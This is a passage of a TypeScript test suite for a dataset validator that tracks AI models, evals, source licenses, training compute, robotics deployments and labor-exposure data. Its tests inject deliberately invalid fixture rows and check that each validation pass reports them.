          source_kind: row.source_kind,
          title: row.title,
          authors_or_org: row.authors_or_org,
          published_at: row.published_at
        })
      )
      if (row.content_sha256 === jsonHash) {
        violations.push(`${row.source_id}: matches synthetic JSON.stringify metadata hash`)
      }
    }
    expect(checked).toBeGreaterThanOrEqual(3097)
    expect(violations).toEqual([])
  })

  test('evals.jsonl contains zero _promax/_proxhigh or -fast sibling-alias collapses (R8 D2)', () => {
    const modelIds = new Set<string>()
    for (const rel of ['data/registries/models.yaml', 'data/registries/models-tier2.jsonl']) {
      const full = join(REPO_ROOT, rel)
      if (rel.endsWith('.yaml')) {
        for (const m of readFileSync(full, 'utf-8').matchAll(/^- id:\s*(\S+)/gm)) {
          if (m[1]) modelIds.add(m[1])
        }
      } else {
        for (const line of readFileSync(full, 'utf-8').split('\n')) {
          if (!line.trim()) continue
          const row = JSON.parse(line) as { id?: string }
          if (row.id) modelIds.add(row.id)
        }
      }
    }
    const rows = readFileSync(join(REPO_ROOT, 'data', 'observations', 'evals.jsonl'), 'utf-8')
      .split('\n')
      .filter((l) => l.trim().length > 0)
      .map((l) => JSON.parse(l) as { obs_id: string; model_id: string })

    const violations: string[] = []
    for (const row of rows) {
      if (/(?:-promax|-proxhigh)(?:$|-)/.test(row.obs_id) && !row.model_id.endsWith('-pro')) {
        if (modelIds.has(`${row.model_id}-pro`)) {
          violations.push(`${row.obs_id}: collapsed onto non-pro ${row.model_id} when ${row.model_id}-pro exists`)
        }
      }
      if (/-fast(?:$|-)/.test(row.obs_id) && !row.model_id.endsWith('-fast')) {
        if (modelIds.has(`${row.model_id}-fast`)) {
          violations.push(`${row.obs_id}: collapsed onto non-fast ${row.model_id} when ${row.model_id}-fast exists`)
        }
      }
    }
    expect(rows.length).toBeGreaterThanOrEqual(9000)
    expect(violations).toEqual([])
  })

  test('non-item archive.org/about/, U.S. state/local .gov portals, and modelcontextprotocol.io docs carry accurate licenses (R8 D3)', () => {
    const stateLocalGovHosts = new Set([
      'gov.ca.gov',
      'capitol.texas.gov',
      'pwcva.gov',
      'atlantaga.gov',
      'loudoun.gov',
      'jlarc.virginia.gov'
    ])
    const rows = readFileSync(join(REPO_ROOT, 'data', 'observations', 'sources.jsonl'), 'utf-8')
      .split('\n')
      .filter((l) => l.trim().length > 0)
      .map((l) => JSON.parse(l) as { source_id: string; canonical_url: string; license_spdx: string })

    let stateLocalOrIaChecked = 0
    let mcpChecked = 0
    const violations: string[] = []
    for (const row of rows) {
      const parsed = new URL(row.canonical_url)
      const host = parsed.hostname.replace(/^www\./i, '').toLowerCase()
      if ((host === 'archive.org' && parsed.pathname.startsWith('/about')) || stateLocalGovHosts.has(host)) {
        stateLocalOrIaChecked += 1
        if (row.license_spdx === 'CC0-1.0') {
          violations.push(`${row.source_id} (${host}${parsed.pathname}): inaccurate CC0-1.0`)
        }
      }
      if (host === 'modelcontextprotocol.io') {
        mcpChecked += 1
        if (row.license_spdx !== 'CC-BY-4.0') {
          violations.push(`${row.source_id} (${host}): expected CC-BY-4.0, got ${row.license_spdx}`)
        }
      }
    }
    expect(stateLocalOrIaChecked).toBeGreaterThanOrEqual(7)
    expect(mcpChecked).toBeGreaterThanOrEqual(1)
    expect(violations).toEqual([])
  })

  test('Pass 4g catches non-monotonic compute low > high bounds with 1.001x tolerance while Zod Pass 1 guards low > mid and mid > high (R8 D4)', () => {
    const tmp = mkdtempSync(join(tmpdir(), 'ai-research-p4g-'))
    try {
      copyRepoToTmp(tmp)
      const computePath = join(tmp, 'data', 'observations', 'compute.jsonl')
      const origCompute = readFileSync(computePath, 'utf-8').trimEnd()
      const templateRow = JSON.parse(origCompute.split('\n')[0] ?? '{}') as Record<string, unknown>
      const base = {
        ...templateRow,
        model_id: 'openai/gpt-4o-may-2024',
        estimation_method: 'epoch_estimate',
        confidence: 'medium'
      }
      const syntheticRows = [
        {
          ...base,
          record_id: 'comp-p4g-low-gt-high-bad',
          training_flops_low: 3e24,
          training_flops_mid: null,
          training_flops_high: 2e24,
          source_id: 'src-epoch-notable-ai-models-2026-12-24'
        },
        {
          ...base,
          record_id: 'comp-p4g-tol-exceed-bad',
          training_flops_low: 1.002e24,
          training_flops_mid: null,
          training_flops_high: 1e24,
          source_id: 'src-system-card-gpt-4o-2024'
        },
        {
          ...base,
          record_id: 'comp-p4g-tol-ok',
          training_flops_low: 1.0005e24,
          training_flops_mid: null,
          training_flops_high: 1e24,
          source_id: 'src-system-card-openai-o1-2024'
        },
        {
          ...base,
          record_id: 'comp-p4g-low-gt-mid-schema',
          training_flops_low: 2e24,
          training_flops_mid: 1e24,
          training_flops_high: 3e24,
          source_id: 'src-system-card-openai-o3-2025'
        },
        {
          ...base,
          record_id: 'comp-p4g-mid-gt-high-schema',
          training_flops_low: 1e24,
          training_flops_mid: 3e24,
          training_flops_high: 2e24,
          source_id: 'src-system-card-claude-4-2025'
        }
      ]
      writeFileSync(computePath, `${origCompute}\n${syntheticRows.map((r) => JSON.stringify(r)).join('\n')}\n`, 'utf-8')
      const rep = validateDataset(tmp)
      expect(
        rep.errors.some(
          (e) =>
            e.pass === 'policy' &&
            e.table === 'compute' &&
            e.location.includes('comp-p4g-low-gt-high-bad') &&
            e.message.includes('training_flops_low') &&
            e.message.includes('exceeds training_flops_high')
        )
      ).toBe(true)
      expect(
        rep.errors.some(
          (e) =>
            e.pass === 'policy' &&
            e.table === 'compute' &&
            e.location.includes('comp-p4g-tol-exceed-bad') &&
            e.message.includes('exceeds training_flops_high')
        )
      ).toBe(true)
      expect(rep.errors.some((e) => e.location.includes('comp-p4g-tol-ok'))).toBe(false)
      // Zod TrainingComputeRecordSchema superRefine guards low > mid and mid > high in Pass 1 (schema)
      const baseLineCount = origCompute.split('\n').length
      const lowGtMidLine = baseLineCount + 4
      const midGtHighLine = baseLineCount + 5
      expect(
        rep.errors.some(
          (e) =>
            e.pass === 'schema' &&
            e.table === 'compute' &&
            e.location.endsWith(`compute.jsonl:${lowGtMidLine}`) &&
            e.message.includes('training_flops_low must be <= training_flops_mid')
        )
      ).toBe(true)
      expect(
        rep.errors.some(
          (e) =>
            e.pass === 'schema' &&
            e.table === 'compute' &&
            e.location.endsWith(`compute.jsonl:${midGtHighLine}`) &&
            e.message.includes('training_flops_mid must be <= training_flops_high')
        )
      ).toBe(true)
    } finally {
      rmSync(tmp, { recursive: true, force: true })
    }
  }, 30_000)

  test('cached .html primaries contain zero hollow Document Viewer iframe shells or < 200 visible chars (R9 D1)', () => {
    const rawRoot = join(REPO_ROOT, '.cache', 'raw')
    if (!existsSync(rawRoot)) return

    const htmlBySha = new Map<string, string>()
    const walkHtml = (dir: string): void => {
      for (const entry of readdirSync(dir)) {
        const full = join(dir, entry)
        const st = statSync(full)
        if (st.isDirectory()) {
          walkHtml(full)
        } else if (entry.endsWith('.html')) {
          const buf = readFileSync(full)
          htmlBySha.set(createHash('sha256').update(buf).digest('hex'), buf.toString('utf-8'))
        }
      }
    }
    walkHtml(rawRoot)

    const rows = readFileSync(join(REPO_ROOT, 'data', 'observations', 'sources.jsonl'), 'utf-8')
      .split('\n')
      .filter((l) => l.trim().length > 0)
      .map((l) => JSON.parse(l) as { source_id: string; canonical_url: string; content_sha256: string | null })

    let checked = 0
    const violations: string[] = []
    for (const row of rows) {
      if (!row.content_sha256) continue
      const html = htmlBySha.get(row.content_sha256)
      if (!html) continue
      checked += 1
      const hasDocViewer = /<title>\s*Document Viewer\s*<\/title>/i.test(html)
      const visible = html
        .replace(/<head[\s\S]*?<\/head>/gi, ' ')
        .replace(/<script[\s\S]*?<\/script>/gi, ' ')
        .replace(/<style[\s\S]*?<\/style>/gi, ' ')
        .replace(/<[^>]+>/g, ' ')
        .replace(/\s+/g, ' ')
        .trim()
      if (hasDocViewer || visible.length < 200) {
        violations.push(
          `${row.source_id} (${row.canonical_url}): docViewer=${hasDocViewer}, visibleLen=${visible.length}`
        )
      }
    }
    expect(checked).toBeGreaterThanOrEqual(150)
    expect(violations).toEqual([])
  })

  test('FLI EU AI Act Explorer, Ireland CRU, and CJEU Curia sources never carry CC-BY-4.0 or permissive snapshot licenses (R10 D2)', () => {
    const rows = readFileSync(join(REPO_ROOT, 'data', 'observations', 'sources.jsonl'), 'utf-8')
      .split('\n')
      .filter((l) => l.trim().length > 0)
      .map((l) => JSON.parse(l) as { source_id: string; canonical_url: string; license_spdx: string })

    let fliChecked = 0
    let cruChecked = 0
    let curiaChecked = 0
    const violations: string[] = []
    for (const row of rows) {
      const host = new URL(row.canonical_url).hostname.replace(/^www\./i, '').toLowerCase()
      const isFli = host === 'artificialintelligenceact.eu'
      const isCru = host === 'cru.ie' || host.endsWith('.cru.ie') || /^cruie-live-.*\.divio-media\.com$/.test(host)
      const isCuria = host === 'curia.europa.eu'
      if (!isFli && !isCru && !isCuria) continue
      if (isFli) fliChecked += 1
      if (isCru) cruChecked += 1
      if (isCuria) curiaChecked += 1
      if (row.license_spdx === 'CC-BY-4.0' || isPermissiveSnapshotLicense(row.license_spdx)) {
        violations.push(`${row.source_id} (${host}): ${row.license_spdx}`)
      }
    }
    expect(fliChecked).toBeGreaterThanOrEqual(3)
    expect(cruChecked).toBeGreaterThanOrEqual(1)
    expect(curiaChecked).toBeGreaterThanOrEqual(1)
    expect(violations).toEqual([])
  })

  test('Epoch explicit thinking/reasoner/reasoning and parenthesized-budget evals never collapse onto zero_shot (R10 D1)', () => {
    const rows = readFileSync(join(REPO_ROOT, 'data', 'observations', 'evals.jsonl'), 'utf-8')
      .split('\n')
      .filter((l) => l.trim().length > 0)
      .map(
        (l) =>
          JSON.parse(l) as {
            obs_id: string
            elicitation_mode: string
            reasoning_effort: string | null
          }
      )

    const byObs = new Map(rows.map((r) => [r.obs_id, r]))
    const explicitThinkObsRe = /(?:^|[-_])(thinking|reasoner|reasoning|deep-think)(?:$|[-_])/i
    const negativeObsRe = /(?:non-reasoning|no-thinking|unknown-thinking)/i
    let checked = 0
    const violations: string[] = []
    for (const row of rows) {
      if (!row.obs_id.startsWith('obs-epoch-')) continue
      if (!explicitThinkObsRe.test(row.obs_id) || negativeObsRe.test(row.obs_id)) continue
      if (row.reasoning_effort === 'none') continue
      checked += 1
      if (row.elicitation_mode === 'zero_shot') {
        violations.push(`${row.obs_id}: elicitation_mode=zero_shot, reasoning_effort=${String(row.reasoning_effort)}`)
      }
    }
    expect(checked).toBeGreaterThanOrEqual(50)
    expect(violations).toEqual([])

    const flash16k = byObs.get('obs-epoch-weirdml-v1-gemini-2-5-flash-preview-04-17-16k-thinking')
    expect(flash16k?.elicitation_mode).toBe('ttc_med')
    expect(flash16k?.reasoning_effort).toBe('medium')

    const flash24k = byObs.get('obs-epoch-arc-agi-1-v1-gemini-2-5-flash-preview-04-17-24k-thinking')
    expect(flash24k?.elicitation_mode).toBe('ttc_high')
    expect(flash24k?.reasoning_effort).toBe('high')

    const fireworksNone = byObs.get('obs-epoch-proofbench-v1-fireworks-deepseek-v3p2')
    expect(fireworksNone?.elicitation_mode).toBe('zero_shot')
    expect(fireworksNone?.reasoning_effort).toBe('none')
  })

  test('validator Pass 4ah rejects bad robotics period, duplicate composite tuple, empty metrics, stock<installs, drifted density, and missing/unknown platform source_ids', () => {
    const tmp = mkdtempSync(join(tmpdir(), 'ai-research-pass4ah-p501-'))
    try {
      cpSync(join(REPO_ROOT, 'data'), join(tmp, 'data'), { recursive: true })
      const deployPath = join(tmp, 'data', 'robotics', 'deployments.jsonl')
      const badRows = [
        {
          record_id: 'rob-p4ah-bad-period',
          country_iso2: 'GLOBAL',
          sector: 'all_industries',
          robot_category: 'industrial_all',
          period: '2025-Q5',
          tracker_methodology: 'ifr_industrial_final',
          observation_kind: 'actual_final',
          annual_installations_units: 1000,
          source_id: 'src-tesla-optimus-20k-week-2026'
        },
        {
          record_id: 'rob-p4ah-dup-a',
          country_iso2: 'US',
          sector: 'all_industries',
          robot_category: 'industrial_all',
          period: '2025',
          tracker_methodology: 'ifr_industrial_final',
          observation_kind: 'actual_final',
          annual_installations_units: 100,
          source_id: 'src-tesla-optimus-20k-week-2026'
        },
        {
          record_id: 'rob-p4ah-dup-b',
          country_iso2: 'US',
          sector: 'all_industries',
          robot_category: 'industrial_all',
          period: '2025',
          tracker_methodology: 'ifr_industrial_final',
          observation_kind: 'actual_final',
          annual_installations_units: 200,
          source_id: 'src-tesla-optimus-20k-week-2026'
        },
        {
          record_id: 'rob-p4ah-empty-metrics',
          country_iso2: 'JP',
          sector: 'all_industries',
          robot_category: 'industrial_all',
          period: '2025',
          tracker_methodology: 'ifr_industrial_final',
          observation_kind: 'actual_final',
          source_id: 'src-tesla-optimus-20k-week-2026'
        },
        {
          record_id: 'rob-p4ah-stock-lt-flow',
          country_iso2: 'DE',
          sector: 'all_industries',
          robot_category: 'industrial_all',
          period: '2025',
          tracker_methodology: 'ifr_industrial_final',
          observation_kind: 'actual_final',
          annual_installations_units: 50000,
          operational_stock_units: 40000,
          source_id: 'src-tesla-optimus-20k-week-2026'
        },
        {
          record_id: 'rob-p4ah-bad-density',
          country_iso2: 'GLOBAL',
          sector: 'warehousing_logistics',
          robot_category: 'warehouse_amr',
          period: '2025',
          tracker_methodology: 'oem_self_disclosed_amr',
          observation_kind: 'oem_disclosed',
          operational_stock_units: 1000000,
          linked_headcount_units: 1576000,
          robot_density_per_10k_workers: 9999,
          linked_org_id: 'amazon',
          source_id: 'src-tesla-optimus-20k-week-2026'
        }
      ]
      writeFileSync(deployPath, `${badRows.map((r) => JSON.stringify(r)).join('\n')}\n`, 'utf-8')
      const platformsPath = join(tmp, 'data', 'robotics', 'platforms.yaml')
      const platformsRaw = readFileSync(platformsPath, 'utf-8')
      writeFileSync(
        platformsPath,
        `${platformsRaw}\n- id: test-p4ah-bad-platform\n  org_id: tesla\n  name: "Bad Platform"\n  form_factor: humanoid_bipedal\n  status: rd_prototype\n  human_teleop_ratio_notes: "Test."\n  embodied_ai_stack: "Test."\n  primary_use_cases: ["Test"]\n  source_ids: []\n  notes: "Test empty source_ids."\n- id: test-p4ah-unknown-src\n  org_id: tesla\n  name: "Unknown Src Platform"\n  form_factor: humanoid_bipedal\n  status: rd_prototype\n  human_teleop_ratio_notes: "Test."\n  embodied_ai_stack: "Test."\n  primary_use_cases: ["Test"]\n  source_ids: ["src-does-not-exist-p4ah"]\n  notes: "Test unknown source_ids."\n`,
        'utf-8'
      )

      const rep = validateDataset(tmp)
      expect(rep.ok).toBe(false)
      expect(
        rep.errors.some((e) => e.location.includes('rob-p4ah-bad-period') && e.message.includes('Pass 4ah period'))
      ).toBe(true)
      expect(
        rep.errors.some((e) => e.location.includes('rob-p4ah-dup-b') && e.message.includes('Pass 4ah duplicate'))
      ).toBe(true)
      expect(
        rep.errors.some(
          (e) => e.location.includes('rob-p4ah-empty-metrics') && e.message.includes('Pass 4ah empty-metric')
        )
      ).toBe(true)
      expect(
        rep.errors.some(
          (e) => e.location.includes('rob-p4ah-stock-lt-flow') && e.message.includes('Pass 4ah stock-flow')
        )
      ).toBe(true)
      expect(
        rep.errors.some(
          (e) => e.location.includes('rob-p4ah-bad-density') && e.message.includes('Pass 4ah headcount-density')
        )
      ).toBe(true)
      expect(
        rep.errors.some((e) => e.location.includes('test-p4ah-bad-platform') && e.message.includes('citation lock'))
      ).toBe(true)
      expect(
        rep.errors.some(
          (e) => e.location.includes('test-p4ah-unknown-src') && e.message.includes('source_ids FK missing')
        )
      ).toBe(true)
    } finally {
      rmSync(tmp, { recursive: true, force: true })
    }
  })

  test('validator Pass 4ai rejects duplicate (org_id, name), inverted Hz, empty anchor, unlabeled sim hours, duplicate FKs, out-of-window date, and uncited intervention pct', () => {
    const tmp = mkdtempSync(join(tmpdir(), 'ai-research-pass4ai-p502-'))
    try {
      cpSync(join(REPO_ROOT, 'data'), join(tmp, 'data'), { recursive: true })
      const vlaPath = join(tmp, 'data', 'robotics', 'embodied-models.jsonl')
      const badRows = [
        {
          id: 'vla-p4ai-dup-a',
          org_id: 'figure-ai',
          name: 'Helix Duplicate',
          release_date: '2025-02-20',
          architecture_type: 'hierarchical_vlm_policy',
          openness_level: 'L0_closed_api',
          control_frequency_hz: 200,
          zero_shot_eval_notes: 'Duplicate tuple test row A.',
          source_id: 'src-tesla-optimus-20k-week-2026'
        },
        {
          id: 'vla-p4ai-dup-b',
          org_id: 'figure-ai',
          name: '  helix duplicate  ',
          release_date: '2025-02-20',
          architecture_type: 'hierarchical_vlm_policy',
          openness_level: 'L0_closed_api',
          control_frequency_hz: 200,
          zero_shot_eval_notes: 'Duplicate tuple test row B.',
          source_id: 'src-tesla-optimus-20k-week-2026'
        },
        {
          id: 'vla-p4ai-inv-hz',
          org_id: 'nvidia',
          name: 'Inverted Hz Model',
          release_date: '2025-03-18',
          architecture_type: 'hierarchical_vlm_policy',
          openness_level: 'L1_open_weights_restricted',
          semantic_loop_frequency_hz: 50,
          control_frequency_hz: 10,
          zero_shot_eval_notes: 'Inverted Hz test.',
          source_id: 'src-tesla-optimus-20k-week-2026'
        },
        {
          id: 'vla-p4ai-empty',
          org_id: 'tesla',
          name: 'Empty Anchor Model',
          release_date: '2026-10-21',
          architecture_type: 'vla_end_to_end',
          openness_level: 'L0_closed_api',
          zero_shot_eval_notes: 'No quantitative or contextual anchor.',
          source_id: 'src-tesla-optimus-20k-week-2026'
        },
        {
          id: 'vla-p4ai-unlabeled-sim',
          org_id: 'nvidia',
          name: 'Unlabeled Sim Model',
          release_date: '2025-05-01',
          architecture_type: 'sim_to_real_rl',
          openness_level: 'L1_open_weights_restricted',
          sim_hours_est: 6500,
          zero_shot_eval_notes: 'Missing sim_engine_or_dataset_notes.',
          source_id: 'src-tesla-optimus-20k-week-2026'
        },
        {
          id: 'vla-p4ai-dup-fks',
          org_id: 'figure-ai',
          name: 'Duplicate FK Model',
          release_date: '2026-01-27',
          architecture_type: 'hierarchical_vlm_policy',
          openness_level: 'L0_closed_api',
          control_frequency_hz: 200,
          linked_platform_ids: ['figure-02', 'figure-02'],
          secondary_source_ids: [
            'src-tesla-optimus-20k-week-2026',
            'src-paper-google-deepmind-rt-1',
            'src-paper-google-deepmind-rt-1'
          ],
          zero_shot_eval_notes: 'Duplicate array FK test.',
          source_id: 'src-tesla-optimus-20k-week-2026'
        },
        {
          id: 'vla-p4ai-bad-date-int',
          org_id: 'google-deepmind',
          name: 'Bad Date And Intervention Model',
          release_date: '2015-01-01',
          architecture_type: 'vla_end_to_end',
          openness_level: 'L0_closed_api',
          human_intervention_rate_pct: 12.5,
          zero_shot_eval_notes: 'Out-of-window date and uncited intervention rate.',
          source_id: 'src-tesla-optimus-20k-week-2026'
        }
      ]
      writeFileSync(vlaPath, `${badRows.map((r) => JSON.stringify(r)).join('\n')}\n`, 'utf-8')
      const rep = validateDataset(tmp)
      expect(rep.ok).toBe(false)
      expect(
        rep.errors.some((e) => e.location.includes('vla-p4ai-dup-b') && e.message.includes('Pass 4ai duplicate'))
      ).toBe(true)
      expect(
        rep.errors.some((e) => e.location.includes('vla-p4ai-inv-hz') && e.message.includes('frequency inversion'))
      ).toBe(true)
      expect(rep.errors.some((e) => e.location.includes('vla-p4ai-empty') && e.message.includes('empty-anchor'))).toBe(
        true
      )
      expect(
        rep.errors.some(
          (e) => e.location.includes('vla-p4ai-unlabeled-sim') && e.message.includes('simulation provenance')
        )
      ).toBe(true)
      expect(
        rep.errors.some(
          (e) => e.location.includes('vla-p4ai-dup-fks') && e.message.includes('linked_platform_ids contains duplicate')
        )
      ).toBe(true)
      expect(
        rep.errors.some(
          (e) =>
            e.location.includes('vla-p4ai-dup-fks') && e.message.includes('secondary_source_ids contains duplicate')
        )
      ).toBe(true)
      expect(
        rep.errors.some(
          (e) => e.location.includes('vla-p4ai-dup-fks') && e.message.includes('repeats primary source_id')
        )
      ).toBe(true)
      expect(
        rep.errors.some(
          (e) => e.location.includes('vla-p4ai-bad-date-int') && e.message.includes('release_date window')
        )
      ).toBe(true)
      expect(
        rep.errors.some(
          (e) => e.location.includes('vla-p4ai-bad-date-int') && e.message.includes('intervention provenance')
        )
      ).toBe(true)
    } finally {
      rmSync(tmp, { recursive: true, force: true })
    }
  })

  test('validator Pass 4aj enforces 19/19 SPOF last_audited_at, platform DoF/period bounds, duplicate platform tuple, and Ring 2B robotics claim completeness', () => {
    const tmp = mkdtempSync(join(tmpdir(), 'ai-research-pass4aj-p503-'))
    try {
      cpSync(join(REPO_ROOT, 'data'), join(tmp, 'data'), { recursive: true })
      appendFileSync(
        join(tmp, 'data', 'geopolitics', 'supply-chokepoints.yaml'),
        `
- id: p4aj-unaudited-spof
  name: "Unaudited SPOF Fixture"
  category: robotics_actuators
  country_iso2s: [JP]
  dominant_geography: "Nagano, JP"
  key_monopoly_companies: ["TestActuator"]
  upstream_dependency_ids: []
  top_country_concentration_pct: 60
  lead_time_to_diversify_years: 4
  kinetic_or_embargo_risk_level: high
  natural_hazard_and_climate_risk: "Seismic."
  engineering_defense_and_resilience: "Redundancy."
  last_audited_at: null
  notes: "Must trigger Pass 4aj 19/19 SPOF completeness lock."
`
      )
      appendFileSync(
        join(tmp, 'data', 'robotics', 'platforms.yaml'),
        `
- id: p4aj-dup-platform
  org_id: tesla
  name: "  tesla optimus (gen 2 / gen 3) "
  form_factor: humanoid_bipedal
  status: internal_pilot
  dof_total: 10
  hand_dof_per_hand: 22
  verified_annual_shipments_units: 500
  verified_shipments_period: null
  human_teleop_ratio_notes: "Fixture."
  embodied_ai_stack: "Fixture."
  primary_use_cases: ["Test"]
  source_ids: ["src-tesla-optimus-20k-week-2026"]
  notes: "Must trigger duplicate tuple, DoF bound, and shipment period guards."
`
      )
      const claimsPath = join(tmp, 'data', 'audits', 'claim-audits.jsonl')
      const badClaim = {
        claim_id: 'claim-p4aj-bad-robotics',
        issuer_org_id: 'figure-ai',
        issuer_role: 'Fixture OEM',
        published_at: '2026-06-01',
        claim_type: 'economic_impact',
        claim_summary: 'Fixture incomplete robotics claim missing caveats and independent source.',
        target_date: null,
        self_reported_value: 1000,
        independent_value: 100,
        hype_delta: 900,
        verification_status: 'partially_verified',
        methodology_caveats: [],
        source_id: 'src-rob-cp-humanoid-2025'
      }
      writeFileSync(
        claimsPath,
        `${readFileSync(claimsPath, 'utf-8').trimEnd()}\n${JSON.stringify(badClaim)}\n`,
        'utf-8'
      )

      const rep = validateDataset(tmp)
      expect(rep.ok).toBe(false)
      expect(
        rep.errors.some(
          (e) => e.location.includes('p4aj-unaudited-spof') && e.message.includes('Pass 4aj 19/19 SPOF completeness')
        )
      ).toBe(true)
      expect(
        rep.errors.some(
          (e) => e.location.includes('p4aj-dup-platform') && e.message.includes('Pass 4aj duplicate robot_platforms')
        )
      ).toBe(true)
      expect(
        rep.errors.some(
          (e) => e.location.includes('p4aj-dup-platform') && e.message.includes('Pass 4aj physical DoF bound')
        )
      ).toBe(true)
      expect(
        rep.errors.some(
          (e) => e.location.includes('p4aj-dup-platform') && e.message.includes('Pass 4aj shipment period guard')
        )
      ).toBe(true)
      expect(
        rep.errors.some(
          (e) =>
            e.location.includes('claim-p4aj-bad-robotics') &&
            e.message.includes('Pass 4aj Ring 2B robotics claim completeness')
        )
      ).toBe(true)
    } finally {
      rmSync(tmp, { recursive: true, force: true })
    }
  })

  test('validator Pass 4ak enforces unique SOC, 9-sector coverage, wage monotonicity/2080h parity, O*NET provenance, FK dedupe, and typing lock', () => {
    const tmp = mkdtempSync(join(tmpdir(), 'ai-research-pass4ak-p505-'))
    try {
      cpSync(join(REPO_ROOT, 'data'), join(tmp, 'data'), { recursive: true })
      const occPath = join(tmp, 'data', 'robotics', 'occupation-exposure.jsonl')
      const baseOcc = {
        soc_or_isco_code: '53-7062',
        title: 'Fixture Mover',
        sector_group: 'warehousing_logistics',
        country_iso2: 'US',
        employment_thousands: 100,
        median_annual_wage_usd: 41600,
        median_hourly_wage_usd: 20,
        annual_wage_p10_usd: 30000,
        annual_wage_p90_usd: 60000,
        cognitive_automation_exposure_0_1: 0.1,
        physical_repetitive_exposure_0_1: 0.65,
        moravec_dexterity_barrier_1_5: 3,
        onet_soc_codes: ['53-7062.00'],
        onet_version: '31.1',
        oews_period: '2025-05',
        onet_dexterity_im_1_5: 3.1,
        onet_unstructured_env_cx_1_5: 2.8,
        onet_physical_proximity_cx_1_5: 3.0,
        onet_routine_motion_cx_1_5: 3.9,
        onet_physical_handling_im_1_5: 4.2,
        onet_indoors_controlled_cx_1_5: 3.4,
        notes: 'Pass 4ak negative test fixture.',
        source_id: 'src-tesla-optimus-20k-week-2026',
        secondary_source_ids: []
      }
      const badRows = [
        { ...baseOcc, occ_id: 'p4ak-dup-a' },
        { ...baseOcc, occ_id: 'p4ak-dup-b' },
        {
          ...baseOcc,
          occ_id: 'p4ak-wage-inv',
          soc_or_isco_code: '53-7065',
          annual_wage_p10_usd: 50000,
          median_hourly_wage_usd: 30
        },
        {
          ...baseOcc,
          occ_id: 'p4ak-missing-onet-fk',
          soc_or_isco_code: '51-2090',
          onet_dexterity_im_1_5: null,
          secondary_source_ids: ['src-tesla-optimus-20k-week-2026']
        },
        {
          ...baseOcc,
          occ_id: 'p4ak-typing-artifact',
          soc_or_isco_code: '43-9021',
          sector_group: 'white_collar_reference',
          physical_repetitive_exposure_0_1: 0.45
        }
      ]
      writeFileSync(occPath, `${badRows.map((r) => JSON.stringify(r)).join('\n')}\n`, 'utf-8')
      const rep = validateDataset(tmp)
      expect(rep.ok).toBe(false)
      expect(
        rep.errors.some(
          (e) => e.location.includes('p4ak-dup-b') && e.message.includes('Pass 4ak duplicate occupation_exposure')
        )
      ).toBe(true)
      expect(
        rep.errors.some((e) => e.location.includes('p4ak-wage-inv') && e.message.includes('Pass 4ak wage quartile'))
      ).toBe(true)
      expect(
        rep.errors.some((e) => e.location.includes('p4ak-wage-inv') && e.message.includes('Pass 4ak wage 2080h parity'))
      ).toBe(true)
      expect(
        rep.errors.some(
          (e) =>
            e.location.includes('p4ak-missing-onet-fk') &&
            e.message.includes('Pass 4ak O*NET/OEWS provenance completeness') &&
            e.message.includes('onet_dexterity_im_1_5')
        )
      ).toBe(true)
      expect(
        rep.errors.some(
          (e) => e.location.includes('p4ak-missing-onet-fk') && e.message.includes('repeats primary source_id')
        )
      ).toBe(true)
      expect(
        rep.errors.some(
          (e) =>
            e.location.includes('p4ak-typing-artifact') && e.message.includes('Pass 4ak keyboard-typing artifact lock')
        )
      ).toBe(true)
      expect(rep.errors.some((e) => e.message.includes('Pass 4ak 9-sector coverage lock'))).toBe(true)
    } finally {
      rmSync(tmp, { recursive: true, force: true })
    }
  })

  test('validator Pass 4al enforces physical_robotics causal metadata, 5-regime coverage, FK uniqueness, pairing, and non-discovery locks', () => {
    const tmp = mkdtempSync(join(tmpdir(), 'ai-research-p4al-'))
    try {
      cpSync(join(REPO_ROOT, 'data'), join(tmp, 'data'), { recursive: true })
      const rctPath = join(tmp, 'data/observations/real-world-rcts.jsonl')
      const baseRob = {
        study_id: 'p4al-base',
        title: 'Pass 4al Fixture',
        study_type: 'causal_econometric_study',
        field_id: 'field/economics-finance',
        sample_size_n: null,
        measured_effect_pct: null,
        perceived_effect_pct: null,
        ci_low: null,
        ci_high: null,
        published_at: '2024-01-01',
        source_id: 'src-p506-acemoglu-restrepo-2020-jpe',
        caveats: 'Pass 4al negative test fixture.',
        study_design: 'quasi_experimental_iv_shift_share',
        domain_pillar: 'physical_robotics',
        novelty_tier: 'not_applicable',
        control_baseline: 'quasi_experimental_counterfactual',
        outcome_metric: 'Employment change',
        tool_or_model_evaluated: 'Industrial robots',
        physical_or_clinical_verified: 'not_applicable',
        evidence_tier: 'E1_DISCLOSED_EXACT',
        country_or_region: 'United States',
        institutional_regime: 'us_wage_arbitrage',
        analysis_unit_level: 'local_labor_market',
        identification_strategy: 'Shift-share IV',
        sample_period: '2010-2020',
        employment_effect_direction: 'negative_displacement',
        wage_effect_summary: 'Negative wages.',
        secondary_source_ids: []
      }
      const badRows = [
        {
          ...baseRob,
          study_id: 'p4al-missing-meta',
          wage_effect_summary: null,
          sample_period: null
        },
        {
          ...baseRob,
          study_id: 'p4al-dup-fk',
          secondary_source_ids: ['src-p506-faber-2020-jie', 'src-p506-faber-2020-jie', baseRob.source_id]
        },
        {
          ...baseRob,
          study_id: 'p4al-iv-nocontrol',
          control_baseline: 'observational_no_control'
        },
        {
          ...baseRob,
          study_id: 'p4al-obs-effect',
          study_design: 'observational_enterprise_audit',
          control_baseline: 'human_standard_tools',
          measured_effect_pct: 5.0
        },
        {
          ...baseRob,
          study_id: 'p4al-bad-tier',
          novelty_tier: 'tier1_in_silico_screening',
          physical_or_clinical_verified: 'in_silico_only'
        }
      ]
      writeFileSync(rctPath, `${badRows.map((r) => JSON.stringify(r)).join('\n')}\n`, 'utf-8')
      const rep = validateDataset(tmp)
      expect(rep.ok).toBe(false)
      expect(
        rep.errors.some(
          (e) => e.location.includes('p4al-missing-meta') && e.message.includes('Pass 4al causal metadata completeness')
        )
      ).toBe(true)
      expect(
        rep.errors.some((e) => e.location.includes('p4al-dup-fk') && e.message.includes('contains duplicate entries'))
      ).toBe(true)
      expect(
        rep.errors.some((e) => e.location.includes('p4al-dup-fk') && e.message.includes('repeats primary source_id'))
      ).toBe(true)
      expect(
        rep.errors.some(
          (e) =>
            e.location.includes('p4al-iv-nocontrol') &&
            e.message.includes('Pass 4al quasi-experimental pairing violation')
        )
      ).toBe(true)
      expect(
        rep.errors.some(
          (e) => e.location.includes('p4al-obs-effect') && e.message.includes('Pass 4al observational audit violation')
        )
      ).toBe(true)
      expect(
        rep.errors.some(
          (e) => e.location.includes('p4al-bad-tier') && e.message.includes('Pass 4al non-discovery lock violation')
        )
      ).toBe(true)
